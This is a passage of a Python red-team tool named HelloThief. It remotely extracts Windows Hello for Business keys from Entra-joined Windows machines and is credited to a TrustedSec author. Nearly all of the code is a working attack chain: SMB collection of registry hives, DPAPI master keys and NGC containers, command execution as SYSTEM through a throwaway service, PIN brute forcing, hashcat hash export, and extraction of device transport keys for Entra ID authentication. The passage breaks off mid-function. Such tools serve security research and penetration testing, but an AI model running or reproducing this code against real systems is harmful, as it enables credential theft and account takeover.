#!/usr/bin/env python3
"""
HelloThief - Remote Windows Hello for Business Key Extraction & Entra ID Auth
==============================================================================
Remotely extracts WHfB private keys from an Entra-joined Windows device via SMB,
decrypts them using DPAPI, and authenticates to Entra ID.

Requires: Local admin credentials on the target (for SMB + remote registry/hive access)
Target:   Windows 10/11 Entra-joined with WHfB enrolled (Software KSP, no TPM)

Attack chain:
  1. SMB → Pull NGC container, CNG keys, DPAPI master keys, SYSTEM/SECURITY hives
  2. Extract DPAPI_SYSTEM from hives → decrypt system master keys
  3. Parse NGC container → identify protector key GUID + encrypted InputData
  4. Decrypt protector CNG key using master key + PIN → extract RSA private key
  5. RSA decrypt InputData → extract DecryptPIN + SignPIN
  6. Decrypt authentication key (login.windows.net) with SignPIN → Entra auth key
  7. (Optional) Decrypt vault key with DecryptPIN → recover cached password
  8. Sign nested JWT with auth key + device key → authenticate to Entra ID for PRT

Author: Justin Mahon, TrustedSec
"""

import argparse
import hashlib
import os
import struct
import sys
import tempfile
import time

from impacket.smbconnection import SMBConnection
from impacket.examples.secretsdump import RemoteOperations
from impacket.dcerpc.v5 import transport, scmr

from dpapick3 import blob as dpapick3_blob
from dpapick3 import masterkey as dpapick3_masterkey
from dpapick3 import registry as dpapick3_registry

from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5

BANNER = r"""
  _   _      _ _     _____ _     _      __
 | | | | ___| | | __|_   _| |__ (_) ___ / _|
 | |_| |/ _ \ | |/ _ \| | | '_ \| |/ _ \ |_
 |  _  |  __/ | | (_) | | | | | | |  __/  _|
 |_| |_|\___|_|_|\___/|_| |_| |_|_|\___|_|

    Remote WHfB Key Extraction & Entra ID Authentication
    TrustedSec | Justin Mahon
"""

NGC_PATH = r"Windows\ServiceProfiles\LocalService\AppData\Local\Microsoft\Ngc"
CRYPTO_KEYS_PATH = r"Windows\ServiceProfiles\LocalService\AppData\Roaming\Microsoft\Crypto\Keys"
MACHINE_CRYPTO_KEYS_PATH = r"ProgramData\Microsoft\Crypto\Keys"
SYSTEM_MASTERKEYS_PATH = r"Windows\System32\Microsoft\Protect\S-1-5-18\User"
SYSTEM_SCOPE_MASTERKEYS_PATH = r"Windows\System32\Microsoft\Protect\S-1-5-18"
SYSTEM_HIVE_PATH = r"Windows\System32\config\SYSTEM"
SECURITY_HIVE_PATH = r"Windows\System32\config\SECURITY"
SYSTEM_VAULT_PATH = r"Windows\System32\config\systemprofile\AppData\Local\Microsoft\Vault\4BF4C442-9B8A-41A0-B380-DD4A704DDB28"

ENTROPY_PROPERTIES = b'6jnkd5J3ZdQDtrsu\x00'
ENTROPY_PRIVATE_KEY = b'xT5rZW5qVVbrvpuA\x00'


def reverse_bytes(data):
    return bytes.fromhex(''.join(reversed([data.hex()[i:i+2] for i in range(0, len(data.hex()), 2)])))


def parse_timestamp(data):
    ts = int(reverse_bytes(data).hex(), 16)
    return time.strftime('%Y-%m-%d %H:%M:%S', time.localtime(ts / 10000000 - 11644473600))


def derive_pin_secret(pin, salt_hex, rounds):
    """Derive the NGC smartcard secret from a WHfB PIN or DecryptPIN.

    For numeric PINs: PIN → hex(bytes) → uppercase → UTF-16LE → PBKDF2 → hex → uppercase → UTF-16LE → SHA-512
    For 64-char hex PINs (DecryptPIN): skip intermediate hex encoding per Windows NGC implementation.
    """
    if len(pin) == 64:
        hex_pin = pin.upper().encode('UTF-16LE').hex()
    else:
        hex_pin = pin.encode().hex().upper().encode('UTF-16LE').hex()
    derived = hashlib.pbkdf2_hmac('sha256', bytes.fromhex(hex_pin), bytes.fromhex(salt_hex), rounds)
    return hashlib.sha512(derived.hex().upper().encode('UTF-16LE')).digest()


class SMBCollector:
    """Collects NGC and DPAPI artifacts from a remote Windows host via SMB."""

    def __init__(self, target, username, password, domain='', lmhash='', nthash=''):
        self.target = target
        self.username = username
        self.password = password
        self.domain = domain
        self.lmhash = lmhash
        self.nthash = nthash
        self.conn = None

    def connect(self):
        print(f'[*] Connecting to {self.target} via SMB...')
        self.conn = SMBConnection(self.target, self.target, timeout=30)
        if self.lmhash or self.nthash:
            self.conn.login(self.username, '', self.domain, self.lmhash, self.nthash)
        else:
            self.conn.login(self.username, self.password, self.domain)
        print(f'[+] Authenticated as {self.domain}\\{self.username}' if self.domain else f'[+] Authenticated as {self.username}')

    def disconnect(self):
        if self.conn:
            self.conn.close()

    def _download_file(self, share, remote_path, local_path):
        os.makedirs(os.path.dirname(local_path), exist_ok=True)
        with open(local_path, 'wb') as f:
            self.conn.getFile(share, remote_path, f.write)

    def _exec_system_cmd(self, command):
        """Execute a command as SYSTEM via SCM (smbexec-style)."""
        import random, string
        rpctransport = transport.SMBTransport(self.conn.getRemoteHost(), filename=r'\svcctl',
                                              smb_connection=self.conn)
        dce = rpctransport.get_dce_rpc()
        dce.connect()
        dce.bind(scmr.MSRPC_UUID_SCMR)
        scmr_handle = scmr.hROpenSCManagerW(dce)['lpScHandle']
        svc_name = 'WHfB' + ''.join(random.choices(string.ascii_lowercase, k=4))
        try:
            scmr.hRCreateServiceW(dce, scmr_handle, svc_name, svc_name,
                                  lpBinaryPathName=f'cmd.exe /c {command}',
                                  dwStartType=scmr.SERVICE_DEMAND_START)
            svc_handle = scmr.hROpenServiceW(dce, scmr_handle, svc_name)['lpServiceHandle']
            try:
                scmr.hRStartServiceW(dce, svc_handle)
            except Exception:
                pass
            time.sleep(3)
            scmr.hRDeleteService(dce, svc_handle)
            scmr.hRCloseServiceHandle(dce, svc_handle)
        except Exception as e:
            print(f'[!] SYSTEM exec failed: {e}')
        scmr.hRCloseServiceHandle(dce, scmr_handle)
        dce.disconnect()

    def _download_directory(self, share, remote_dir, local_dir, skip_dirs=None):
        os.makedirs(local_dir, exist_ok=True)
        try:
            items = self.conn.listPath(share, remote_dir + '\\*')
        except Exception as e:
            print(f'[!] Cannot list {remote_dir}: {e}')
            return
        for item in items:
            name = item.get_longname()
            if name in ('.', '..'):
                continue
            if skip_dirs and name in skip_dirs and item.is_directory():
                continue
            remote_path = f'{remote_dir}\\{name}'
            local_path = os.path.join(local_dir, name)
            if item.is_directory():
                self._download_directory(share, remote_path, local_path)
            else:
                try:
                    self._download_file(share, remote_path, local_path)
                except Exception as e:
                    print(f'[!] Failed to download {remote_path}: {e}')

    def collect(self, output_dir):
        print('[*] Collecting artifacts via C$ share...')

        # Registry hives: use Remote Registry protocol (same as secretsdump)
        print('[*]   Saving registry hives via Remote Registry...')
        remote_ops = RemoteOperations(self.conn, False)
        remote_ops.enableRegistry()

        system_remote = None
        security_remote = None
        try:
            os.makedirs(output_dir, exist_ok=True)
            from impacket.dcerpc.v5 import rrp
            import random, string

            def save_hive(rrp_conn, hive_name, local_path):
                tmp_name = ''.join([random.choice(string.ascii_letters) for _ in range(8)]) + '.tmp'
                ans = rrp.hOpenLocalMachine(rrp_conn)
                reg_handle = ans['phKey']
                ans = rrp.hBaseRegCreateKey(rrp_conn, reg_handle, hive_name)
                key_handle = ans['phkResult']
                rrp.hBaseRegSaveKey(rrp_conn, key_handle, '..\\Temp\\' + tmp_name)
                rrp.hBaseRegCloseKey(rrp_conn, key_handle)
                rrp.hBaseRegCloseKey(rrp_conn, reg_handle)
                self._download_file('C$', 'Windows\\Temp\\' + tmp_name, local_path)
                self.conn.deleteFile('C$', 'Windows\\Temp\\' + tmp_name)

            rrp_conn = remote_ops.getRRP()
            save_hive(rrp_conn, 'SYSTEM', os.path.join(output_dir, 'SYSTEM'))
            print('[+]   SYSTEM hive saved')
            save_hive(rrp_conn, 'SECURITY', os.path.join(output_dir, 'SECURITY'))
            print('[+]   SECURITY hive saved')
        except Exception as e:
            remote_ops.finish()
            raise e

        print('[*]   NGC container...')
        ngc_local = os.path.join(output_dir, 'Ngc')
        self._download_directory('C$', NGC_PATH, ngc_local)
        ngc_has_data = any(
            f.endswith('.dat') for root, _, files in os.walk(ngc_local) for f in files
        ) if os.path.exists(ngc_local) else False
        if not ngc_has_data:
            print('[*]   NGC ACLs blocked direct access, using SYSTEM-level copy...')
            tmp_remote = r'Windows\Temp\ngc_export'
            src = r'C:\Windows\ServiceProfiles\LocalService\AppData\Local\Microsoft\Ngc'
            self._exec_system_cmd(f'robocopy "{src}" "C:\\Windows\\Temp\\ngc_export" /E /COPY:DAT /NFL /NDL /NJH /NJS')
            self._download_directory('C$', tmp_remote, ngc_local)
            self._exec_system_cmd(r'rmdir /s /q "C:\Windows\Temp\ngc_export"')

        print('[*]   CNG Crypto Keys...')
        self._download_directory('C$', CRYPTO_KEYS_PATH, os.path.join(output_dir, 'CryptoKeys'))

        print('[*]   System DPAPI master keys (user-scope)...')
        self._download_directory('C$', SYSTEM_MASTERKEYS_PATH, os.path.join(output_dir, 'MasterKeys'))

        print('[*]   System DPAPI master keys (system-scope)...')
        self._download_directory('C$', SYSTEM_SCOPE_MASTERKEYS_PATH, os.path.join(output_dir, 'SystemMasterKeys'),
                                 skip_dirs=['User'])

        print('[*]   Machine CNG Crypto Keys...')
        self._download_directory('C$', MACHINE_CRYPTO_KEYS_PATH, os.path.join(output_dir, 'MachineCryptoKeys'))

        print('[*]   Machine certificates...')
        self._extract_machine_certs(rrp_conn, output_dir)

        print('[*]   System vault (NGC password cache)...')
        self._download_directory('C$', SYSTEM_VAULT_PATH, os.path.join(output_dir, 'Vault'))

        print('[*]   NGC encrypted password from registry...')
        self._extract_ngcpin_registry(rrp_conn, output_dir)

        remote_ops.finish()
        print('[+] Collection complete.')

    def _extract_machine_certs(self, rrp_conn, output_dir):
        """Extract machine certificates using existing RRP connection."""
        from impacket.dcerpc.v5 import rrp

        ans = rrp.hOpenLocalMachine(rrp_conn)
        reg_handle = ans['phKey']

        cert_dir = os.path.join(output_dir, 'Certs')
        os.makedirs(cert_dir, exist_ok=True)

        try:
            ans = rrp.hBaseRegOpenKey(rrp_conn, reg_handle, r'SOFTWARE\Microsoft\SystemCertificates\My\Certificates')
            certs_handle = ans['phkResult']
            i = 0
            while True:
                try:
                    ans = rrp.hBaseRegEnumKey(rrp_conn, certs_handle, i)
                    thumbprint = ans['lpNameOut'].rstrip('\x00')
                    i += 1

                    tp_path = rf'SOFTWARE\Microsoft\SystemCertificates\My\Certificates\{thumbprint}'
                    tp_ans = rrp.hBaseRegOpenKey(rrp_conn, reg_handle, tp_path)
                    tp_handle = tp_ans['phkResult']

                    blob_ans = rrp.hBaseRegQueryValue(rrp_conn, tp_handle, 'Blob')
                    blob_data = bytes(blob_ans[1])

                    offset = 0
                    while offset < len(blob_data) - 12:
                        prop_id = int.from_bytes(blob_data[offset:offset+4], 'little')
                        prop_len = int.from_bytes(blob_data[offset+8:offset+12], 'little')
                        if prop_id == 0x20:
                            cert_der = blob_data[offset+12:offset+12+prop_len]
                            cert_path = os.path.join(cert_dir, f'{thumbprint}.der')
                            with open(cert_path, 'wb') as f:
                                f.write(cert_der)
                            print(f'[+]   Certificate: {thumbprint}')
                            break
                        offset += 12 + prop_len

                    rrp.hBaseRegCloseKey(rrp_conn, tp_handle)
                except rrp.DCERPCSessionError:
                    break
            rrp.hBaseRegCloseKey(rrp_conn, certs_handle)
        except Exception as e:
            print(f'[!]   Could not extract certificates: {e}')

        rrp.hBaseRegCloseKey(rrp_conn, reg_handle)

    def _extract_ngcpin_registry(self, rrp_conn, output_dir):
        """Extract NGC encrypted password from remote registry."""
        from impacket.dcerpc.v5 import rrp
        import json

        ans = rrp.hOpenLocalMachine(rrp_conn)
        reg_handle = ans['phKey']

        try:
            creds_path = r'SOFTWARE\Microsoft\Windows\CurrentVersion\Authentication\LogonUI\NgcPin\Credentials'
            ans = rrp.hBaseRegOpenKey(rrp_conn, reg_handle, creds_path)
            creds_handle = ans['phkResult']

            ngcpin_dir = os.path.join(output_dir, 'NgcPin')
            os.makedirs(ngcpin_dir, exist_ok=True)

            i = 0
            while True:
                try:
                    ans = rrp.hBaseRegEnumKey(rrp_conn, creds_handle, i)
                    sid = ans['lpNameOut'].rstrip('\x00')
                    i += 1

                    sid_path = creds_path + '\\' + sid
                    sid_ans = rrp.hBaseRegOpenKey(rrp_conn, reg_handle, sid_path)
                    sid_handle = sid_ans['phkResult']

                    pwd_ans = rrp.hBaseRegQueryValue(rrp_conn, sid_handle, 'EncryptedPassword')
                    enc_pwd = bytes(pwd_ans[1])

                    out_file = os.path.join(ngcpin_dir, f'{sid}.bin')
                    with open(out_file, 'wb') as f:
                        f.write(enc_pwd)
                    print(f'[+]   NgcPin encrypted password for SID: {sid}')

                    rrp.hBaseRegCloseKey(rrp_conn, sid_handle)
                except rrp.DCERPCSessionError:
                    break

            rrp.hBaseRegCloseKey(rrp_conn, creds_handle)
        except Exception as e:
            print(f'[!]   Could not extract NgcPin registry data: {e}')

        rrp.hBaseRegCloseKey(rrp_conn, reg_handle)


class NGCParser:
    """Parses the NGC container structure."""

    def __init__(self, ngc_dir):
        self.ngc_dir = ngc_dir
        self.containers = []

    def parse(self):
        for guid in os.listdir(self.ngc_dir):
            guid_path = os.path.join(self.ngc_dir, guid)
            if not os.path.isdir(guid_path):
                continue

            container = {'guid': guid}

            sid_path = os.path.join(guid_path, '1.dat')
            if os.path.exists(sid_path):
                with open(sid_path, 'rb') as f:
                    container['sid'] = f.read().decode('utf-16-le').strip('\x00')

            provider_path = os.path.join(guid_path, '7.dat')
            if os.path.exists(provider_path):
                with open(provider_path, 'rb') as f:
                    container['provider'] = f.read().decode('utf-16-le').strip('\x00')

            container['protectors'] = self._parse_protectors(os.path.join(guid_path, 'Protectors'))
            container['items'] = self._parse_items(guid_path)

            self.containers.append(container)

        return self.containers

    def _parse_protectors(self, protectors_dir):
        protectors = []
        if not os.path.exists(protectors_dir):
            return protectors
        for name in os.listdir(protectors_dir):
            pdir = os.path.join(protectors_dir, name)
            if not os.path.isdir(pdir):
                continue
            protector = {'name': name}

            with open(os.path.join(pdir, '1.dat'), 'rb') as f:
                protector['provider'] = f.read().decode('utf-16-le').strip('\x00')

            key_path = os.path.join(pdir, '2.dat')
            if os.path.exists(key_path):
                try:
                    with open(key_path, 'rb') as f:
                        protector['key_guid'] = f.read().decode('utf-16-le').strip('\x00')
                except:
                    protector['key_guid'] = ''
            else:
                protector['key_guid'] = ''

            ts_path = os.path.join(pdir, '9.dat')
            if os.path.exists(ts_path):
                with open(ts_path, 'rb') as f:
                    protector['timestamp'] = parse_timestamp(f.read())

            data_path = os.path.join(pdir, '15.dat')
            if os.path.exists(data_path):
                with open(data_path, 'rb') as f:
                    protector['input_data'] = f.read()
            else:
                protector['input_data'] = b''

            protectors.append(protector)
        return protectors

    def _parse_items(self, guid_path):
        items = []
        for folder in os.listdir(guid_path):
            folder_path = os.path.join(guid_path, folder)
            if not folder.startswith('{') or not os.path.isdir(folder_path):
                continue
            if folder == os.path.basename(guid_path):
                continue
            for subfolder in os.listdir(folder_path):
                sub_path = os.path.join(folder_path, subfolder)
                if subfolder.startswith('{') or not os.path.isdir(sub_path):
                    continue
                item = {'hash': subfolder, 'parent_guid': folder}
                dat1 = os.path.join(sub_path, '1.dat')
                dat2 = os.path.join(sub_path, '2.dat')
                dat3 = os.path.join(sub_path, '3.dat')
                if os.path.exists(dat1):
                    with open(dat1, 'rb') as f:
                        item['name'] = f.read().decode('utf-16-le').strip('\x00')
                if os.path.exists(dat2):
                    with open(dat2, 'rb') as f:
                        item['provider'] = f.read().decode('utf-16-le').strip('\x00')
                if os.path.exists(dat3):
                    with open(dat3, 'rb') as f:
                        item['key_guid'] = f.read().decode('utf-16-le').strip('\x00')
                items.append(item)
        return items

    def get_protector_key_guid(self, container):
        for p in container.get('protectors', []):
            if p.get('provider') == 'Microsoft Software Key Storage Provider' and p.get('key_guid'):
                return p['key_guid'], p.get('input_data', b'')
        return None, None

    def get_vault_key_guid(self, container):
        for item in container.get('items', []):
            if item.get('name') == '//9DDC52DB-DC02-4A8C-B892-38DEF4FA748F':
                return item.get('key_guid')
        return None

    def get_auth_key_guid(self, container):
        """Find the NGC authentication key (login.windows.net/...) GUID."""
        for item in container.get('items', []):
            if item.get('name', '').startswith('login.windows.net/'):
                return item.get('key_guid'), item.get('name')
        return None, None


class CNGKeyFile:
    """Parses a CNG key file from the Crypto\\Keys directory."""

    def __init__(self, filepath):
        with open(filepath, 'rb') as f:
            self.data = f.read()
        self.description = ''
        self.fields = []
        self._parse()

    def _parse(self):
        data = self.data
        # Header
        descr_len = int(reverse_bytes(data[8:12]).hex(), 16)
        num_fields = int(reverse_bytes(data[14:16]).hex(), 16)
        self.description = data[44:44+descr_len].decode('utf-16-le', errors='ignore').strip('\x00')

        # Field lengths are at offset 16, 4 bytes each
        field_lengths = []
        for i in range(num_fields):
            fl = int(reverse_bytes(data[16+(4*i):16+(4*i)+4]).hex(), 16)
            field_lengths.append(fl)

        # Field data starts after header
        offset = 44 + descr_len
        for fl in field_lengths:
            self.fields.append(data[offset:offset+fl])
            offset += fl

    @property
    def public_key_field(self):
        return self.fields[0] if len(self.fields) > 0 else b''

    @property
    def private_key_properties_blob(self):
        return self.fields[1] if len(self.fields) > 1 else b''

    @property
    def private_key_blob(self):
        return self.fields[2] if len(self.fields) > 2 else b''


def parse_private_key_properties(decrypted_hex):
    """Parse NGC private key properties to extract PBKDF2 salt and rounds."""
    data = bytes.fromhex(decrypted_hex)
    properties = {}
    offset = 0
    while offset < len(data):
        if offset + 4 > len(data):
            break
        struct_len = int(reverse_bytes(data[offset:offset+4]).hex(), 16)
        if struct_len == 0 or offset + struct_len > len(data):
            break
        prop_data = data[offset:offset+struct_len]
        if len(prop_data) >= 20:
            name_len = int(reverse_bytes(prop_data[12:16]).hex(), 16)
            prop_len = int(reverse_bytes(prop_data[16:20]).hex(), 16)
            if len(prop_data) >= 20 + name_len + prop_len:
                name = prop_data[20:20+name_len].decode('utf-16-le', errors='ignore').strip('\x00')
                value = prop_data[20+name_len:20+name_len+prop_len]
                properties[name] = value
        offset += struct_len
    return properties


def parse_rsa2_blob(data):
    """Parse a BCRYPT_RSAKEY_BLOB (RSA2 private key)."""
    if data[:4] != b'RSA2':
        raise ValueError(f'Not an RSA2 blob: {data[:4]}')
    bit_len = int(reverse_bytes(data[4:8]).hex(), 16)
    pub_exp_len = int(reverse_bytes(data[8:12]).hex(), 16)
    modulus_len = int(reverse_bytes(data[12:16]).hex(), 16)
    p_len = int(reverse_bytes(data[16:20]).hex(), 16)
    q_len = int(reverse_bytes(data[20:24]).hex(), 16)

    offset = 24
    e = int(reverse_bytes(data[offset:offset+pub_exp_len]).hex(), 16)
    offset += pub_exp_len
    n = int(data[offset:offset+modulus_len].hex(), 16)
    offset += modulus_len
    p = int(data[offset:offset+p_len].hex(), 16)
    offset += p_len
    q = int(data[offset:offset+q_len].hex(), 16)

    # Compute private exponent
    phi = (p - 1) * (q - 1)
    d = pow(e, -1, phi)

    rsa_key = RSA.construct((n, e, d, p, q))
    print(f'[+] RSA key: {bit_len}-bit')
    return rsa_key


def parse_decrypt_pin(cleartext):
    """Extract DecryptPIN from RSA-decrypted protector InputData."""
    if len(cleartext) < 96:
        raise ValueError(f'Decrypted data too short: {len(cleartext)} bytes (need >=96)')
    # Last 96 bytes: [unknown_32][decrypt_pin_32][sign_pin_32]
    decrypt_pin = cleartext[-(32*2):-32]
    sign_pin = cleartext[-32:]
    return decrypt_pin, sign_pin


def decrypt_ngc_key(crypto_keys_dir, target_guid, master_keys, pin=None, salt_hex=None, rounds=None, brute_force=False, pin_length=4, hashcat_only=False, hash_file_path=None, pin_complex=False, pin_wordlist=None):
    """Decrypt a CNG key file matching the target GUID.

    Returns the decrypted RSA private key blob, or None on failure.
    """
    for filename in os.listdir(crypto_keys_dir):
        filepath = os.path.join(crypto_keys_dir, filename)
        if not os.path.isfile(filepath):
            continue

        try:
            cng_key = CNGKeyFile(filepath)
        except Exception:
            continue

        if target_guid not in cng_key.description:
            continue

        print(f'[+] Found CNG key file: {filename}')
        print(f'[+] Key GUID: {cng_key.description}')

        # Decrypt Field 1: Private Key Properties
        pkp_blob = dpapick3_blob.DPAPIBlob(cng_key.private_key_properties_blob)

        mk_guid = pkp_blob.mkguid.encode() if isinstance(pkp_blob.mkguid, str) else pkp_blob.mkguid
        matched_mk = None
        for mk_id, mk_data in master_keys.items():
            if mk_id.lower().replace('{', '').replace('}', '') in mk_guid.decode().lower():
                matched_mk = mk_data
                break

        if matched_mk is None:
            print(f'[-] No matching master key for GUID {mk_guid}')
            continue

        pkp_blob.decrypt(matched_mk, entropy=ENTROPY_PROPERTIES)
        if not pkp_blob.decrypted:
            print('[-] Failed to decrypt private key properties')
            continue

        print('[+] Private key properties decrypted')
        properties = parse_private_key_properties(pkp_blob.cleartext.hex())

        if 'NgcSoftwareKeyPbkdf2Salt' in properties:
            found_salt = properties['NgcSoftwareKeyPbkdf2Salt'].hex()
            print(f'[+] PBKDF2 Salt: {found_salt}')
        if 'NgcSoftwareKeyPbkdf2Round' in properties:
            found_rounds = int(reverse_bytes(properties['NgcSoftwareKeyPbkdf2Round']).hex(), 16)
            print(f'[+] PBKDF2 Rounds: {found_rounds}')

        # Decrypt Field 2: Private Key Material
        pk_blob = dpapick3_blob.DPAPIBlob(cng_key.private_key_blob)

        # Try without PIN first (some keys don't need it)
        pk_blob.decrypt(matched_mk, entropy=ENTROPY_PRIVATE_KEY)
        if pk_blob.decrypted:
            print('[+] Private key decrypted (no PIN needed)')
            return pk_blob.cleartext

        # Need PIN — use salt/rounds from properties if not provided
        if salt_hex is None and 'NgcSoftwareKeyPbkdf2Salt' in properties:
            salt_hex = found_salt
            rounds = found_rounds
        if salt_hex is None:
            print('[-] Key requires PIN but no salt found in properties')
            return None

        if pin is not None and salt_hex is not None and rounds is not None and not hashcat_only:
            pin_secret = derive_pin_secret(pin, salt_hex, rounds)
            # Need a fresh blob object since decrypt modifies state
            pk_blob = dpapick3_blob.DPAPIBlob(cng_key.private_key_blob)
            pk_blob.decrypt(matched_mk, entropy=ENTROPY_PRIVATE_KEY, smartCardSecret=pin_secret)
            if pk_blob.decrypted:
                print(f'[+] Private key decrypted with PIN')
                return pk_blob.cleartext
            else:
                print(f'[-] Failed to decrypt with provided PIN')
                return None
        if salt_hex is not None and rounds is not None and (brute_force or hashcat_only or pin_wordlist):
            hashcat_hash = (
                f'$WINHELLO$*{pk_blob.hashAlgo.name.upper()}*{rounds}*{salt_hex}'
                f'*{pk_blob.sign.hex()}*{matched_mk.hex()}*{pk_blob.hmac.hex()}'
                f'*{pk_blob.blob.hex()}*{ENTROPY_PRIVATE_KEY.hex()}'
            )
            hash_file = hash_file_path or os.path.join(os.path.dirname(crypto_keys_dir), 'whfb_pin.hc28100')
            with open(hash_file, 'w') as f:
                f.write(hashcat_hash + '\n')
            print(f'[+] Hashcat hash exported to: {hash_file}')
            if pin_complex:
                print(f'[+] Crack with: hashcat -m 28100 {hash_file} -a 3 ?a?a?a?a?a?a?a?a')
            else:
                print(f'[+] Crack with: hashcat -m 28100 {hash_file} -a 3 ?d?d?d?d?d?d?d?d')

            if hashcat_only:
                print('[*] Hashcat-only mode — skipping brute force')
                return None

            # Wordlist mode
            if pin_wordlist:
                if not os.path.isfile(pin_wordlist):
                    print(f'[-] Wordlist not found: {pin_wordlist}')
                    return None
                with open(pin_wordlist, 'r', errors='ignore') as wl:
                    candidates = [line.strip() for line in wl if line.strip()]
                print(f'[*] Wordlist brute force: {len(candidates)} candidates from {pin_wordlist}')
                brute_start = time.time()
                for idx, test_pin in enumerate(candidates):
                    if idx % 5000 == 0 and idx > 0:
                        print(f'[*]   {idx}/{len(candidates)} ({idx*100//len(candidates)}%)...')
                    pin_secret = derive_pin_secret(test_pin, salt_hex, rounds)
                    pk_blob_attempt = dpapick3_blob.DPAPIBlob(cng_key.private_key_blob)
                    pk_blob_attempt.decrypt(matched_mk, entropy=ENTROPY_PRIVATE_KEY, smartCardSecret=pin_secret)
                    if pk_blob_attempt.decrypted:
                        elapsed = time.time() - brute_start
                        print(f'[+] PIN found: {test_pin} (in {elapsed:.1f}s)')
                        return pk_blob_attempt.cleartext
                print(f'[-] Wordlist exhausted ({len(candidates)} candidates)')
                return None

            # Brute force mode
            if pin_complex:
                import itertools
                charset = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'
                total = len(charset) ** pin_length
                print(f'[*] Complex brute force: {pin_length}-char PINs, {len(charset)}-char set ({total} attempts)')
                if total > 50_000_000:
                    print(f'[!] WARNING: {total} combinations will take ~{total * 0.0015 / 3600:.0f} hours. Use hashcat instead.')
                brute_start = time.time()
                count = 0
                for combo in itertools.product(charset, repeat=pin_length):
                    test_pin = ''.join(combo)
                    if count % 10000 == 0 and count > 0:
                        print(f'[*]   {count}/{total} ({count*100//total}%)...')
                    count += 1
                    pin_secret = derive_pin_secret(test_pin, salt_hex, rounds)
                    pk_blob_attempt = dpapick3_blob.DPAPIBlob(cng_key.private_key_blob)
                    pk_blob_attempt.decrypt(matched_mk, entropy=ENTROPY_PRIVATE_KEY, smartCardSecret=pin_secret)
                    if pk_blob_attempt.decrypted:
                        elapsed = time.time() - brute_start
                        print(f'[+] PIN found: {test_pin} (in {elapsed:.1f}s)')
                        return pk_blob_attempt.cleartext
                print(f'[-] Complex brute force exhausted ({total} combinations)')
                return None
            else:
                max_pin = 10 ** pin_length
                est_sec = max_pin * 0.0015
                print(f'[*] Brute forcing {pin_length}-digit PINs ({max_pin} attempts, est. {est_sec/60:.0f} min)...')
                brute_start = time.time()
                for i in range(max_pin):
                    test_pin = f'{i:0{pin_length}d}'
                    if i % 10000 == 0 and i > 0:
                        print(f'[*]   {i}/{max_pin} ({i*100//max_pin}%)...')
                    pin_secret = derive_pin_secret(test_pin, salt_hex, rounds)
                    pk_blob_attempt = dpapick3_blob.DPAPIBlob(cng_key.private_key_blob)
                    pk_blob_attempt.decrypt(matched_mk, entropy=ENTROPY_PRIVATE_KEY, smartCardSecret=pin_secret)
                    if pk_blob_attempt.decrypted:
                        elapsed = time.time() - brute_start
                        print(f'[+] PIN found: {test_pin} (in {elapsed:.1f}s)')
                        return pk_blob_attempt.cleartext
                print(f'[-] PIN brute force exhausted ({"0"*pin_length}-{max_pin-1})')
                return None
        else:
            print('[-] Key requires PIN but none provided')
            return None

    print(f'[-] No CNG key file found matching GUID: {target_guid}')
    return None


def decrypt_system_master_keys(masterkeys_dir, system_hive_path, security_hive_path):
    """Decrypt system DPAPI master keys using DPAPI_SYSTEM from registry hives."""
    print('[*] Extracting DPAPI_SYSTEM from registry hives...')

    reg = dpapick3_registry.Regedit()
    secrets = reg.get_lsa_secrets(security_hive_path, system_hive_path)
    dpapi_system = secrets.get('DPAPI_SYSTEM', {}).get('CurrVal')

    if dpapi_system is None:
        print('[-] Failed to extract DPAPI_SYSTEM')
        return {}

    print(f'[+] DPAPI_SYSTEM extracted ({len(dpapi_system)} bytes)')

    mkp = dpapick3_masterkey.MasterKeyPool()
    mkp.loadDirectory(masterkeys_dir)
    mkp.addSystemCredential(dpapi_system)
    count = mkp.try_credential_hash(None, None)
    print(f'[+] Decrypted {count} master key(s)')

    # Build a dict of GUID → decrypted key bytes
    decrypted = {}
    for guid in os.listdir(masterkeys_dir):
        if guid.startswith('.'):
            continue
        try:
            mks = mkp.getMasterKeys(guid.encode())
            for mk in mks:
                if mk.decrypted:
                    decrypted[guid] = mk.get_key()
        except:
            pass

    return decrypted


def export_pem(rsa_key, output_path):
    """Export RSA key to PEM format."""
    pem = rsa_key.export_key('PEM')
    with open(output_path, 'wb') as f:
        f.write(pem)
    print(f'[+] PEM key saved to: {output_path}')


def extract_transport_keys(crypto_keys_dir, master_keys):
    """Extract AAD device transport keys (ECDSA P-256, no PIN needed)."""
    from cryptography.hazmat.primitives.asymmetric import ec
    from cryptography.hazmat.backends import default_backend
    from cryptography.hazmat.primitives import serialization

    transport_keys = {}
    for filename in os.listdir(crypto_keys_dir):
        filepath = os.path.join(crypto_keys_dir, filename)
        if not os.path.isfile(filepath):
            continue
        try:
            cng_key = CNGKeyFile(filepath)
        except:
            continue
        if not cng_key.description.startswith('AAD.'):
            continue

        pk_blob = dpapick3_blob.DPAPIBlob(cng_key.private_key_blob)
        mk_guid = pk_blob.mkguid.encode() if isinstance(pk_blob.mkguid, str) else pk_blob.mkguid
        matched_mk = None
        for mk_id, mk_data in master_keys.items():
            if mk_id.lower().replace('{', '').replace('}', '') in mk_guid.decode().lower():
                matched_mk = mk_data
                break

        if matched_mk is None:
            continue

        pk_blob.decrypt(matched_mk, entropy=ENTROPY_PRIVATE_KEY)
        if not pk_blob.decrypted:
            continue

        data = pk_blob.cleartext
        if data[:4] != b'ECS2':
            continue

        key_len = int(reverse_bytes(data[4:8]).hex(), 16)
        d = int.from_bytes(data[8+2*key_len:8+3*key_len], 'big')
        priv_key = ec.derive_private_key(d, ec.SECP256R1(), default_backend())

        key_id = cng_key.description.replace('AAD.', '')
        transport_keys[key_id] = priv_key
        print(f'[+] Transport key extracted: {cng_key.description} (ECDSA P-256)')

    return transport_keys


def find_device_cert_for_keys(certs_dir, transport_keys):
    """Find the device certificate and its matching transport key.
    Returns (transport_key_id, cert, cert_der) or (None, None, None).
    """
    import uuid
    from cryptography import x509
    from cryptography.hazmat.backends import default_backend

    if not os.path.exists(certs_dir):
        return None, None, None

    # Load all certs
    certs = []
    for cert_file in os.listdir(certs_dir):
        if not cert_file.endswith('.der'):
            continue
        with open(os.path.join(certs_dir, cert_file), 'rb') as f:
            cert_der = f.read()
        try:
            cert = x509.load_der_x509_certificate(cert_der, default_backend())
            certs.append((cert, cert_der))
        except:
            continue

    # Match by OID 1.2.840.113556.1.5.284.3 (transport key GUID)
    for cert, cert_der in certs:
        for ext in cert.extensions:
            if ext.oid.dotted_string == '1.2.840.113556.1.5.284.3':
